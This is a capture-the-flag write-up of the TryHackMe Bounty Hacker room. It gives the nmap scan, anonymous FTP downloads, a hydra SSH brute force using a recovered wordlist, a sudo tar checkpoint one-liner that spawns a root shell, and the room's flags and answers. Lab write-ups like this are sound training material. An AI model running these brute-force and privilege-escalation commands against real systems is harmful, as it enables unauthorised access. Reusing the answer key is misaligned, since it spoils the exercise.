# TryHackMe — Bounty Hacker (cowboyhacker)

- Date: 2026-12-05 (Asia/Karachi)
- Account: Arbaz Ahmed Naveed (arbazchuahan)
- Room: https://tryhackme.com/room/cowboyhacker
- Result: Room completed 100%
- AttackBox IP: 10.49.144.93
- Lab machine IP: 10.49.163.153 (Bounty Hacker-badr)

## Enumeration
`nmap -sV 10.49.163.153`
- 21/tcp open ftp — vsftpd 3.0.5
- 22/tcp open ssh — OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (protocol 2.0)
- 80/tcp open http — Apache httpd 2.4.41 ((Ubuntu))

## FTP task list
Anonymous FTP login to 10.49.163.153 (`ftp`, user `anonymous`) listed `locks.txt` and `task.txt`; both were downloaded.
- `task.txt`:
  ```
  1.) Protect Vicious.
  2.) Plan for Red Eye pickup on the moon.
  -lin
  ```
  Author: lin
- `locks.txt`: 26 variants of RedDragonSyndicate (case/leetspeak variants).

## Brute force
- `hydra -l lin -P locks.txt ftp://10.49.163.153` — 0 valid passwords.
- `hydra -l lin -P locks.txt ssh://10.49.163.153` — found:
  - login: lin
  - password: RedDr4gonSynd1cat3
  - Service to brute-force with the found text file: SSH

## SSH access and user flag
`ssh lin@10.49.163.153` with the password above. In `~/Desktop`, `cat user.txt`:
- user.txt: THM{CR1M3_SyNd1C4T3}

## Privilege escalation to root
`sudo -l` (password RedDr4gonSynd1cat3) showed:
```
User lin may run the following commands on ip-10-49-163-153:
    (root) /bin/tar
```
Escalated with the GTFOBins tar checkpoint technique:
```
sudo /bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```
Then as root, `cat /root/root.txt`:
- root.txt: THM{80UN7Y_h4cK3r}

## Room answers submitted (all Correct)
- Deploy the machine: Correct
- Find open ports: 21, 22, 80
- Who wrote the task list? lin
- What service can you bruteforce with the text file found? SSH
- What is the users password? RedDr4gonSynd1cat3
- user.txt: THM{CR1M3_SyNd1C4T3}
- root.txt: THM{80UN7Y_h4cK3r}
- Room progress: 100% (completed)

No payment was made. Nothing was pushed to GitHub; pushing awaits the user's fresh approval.
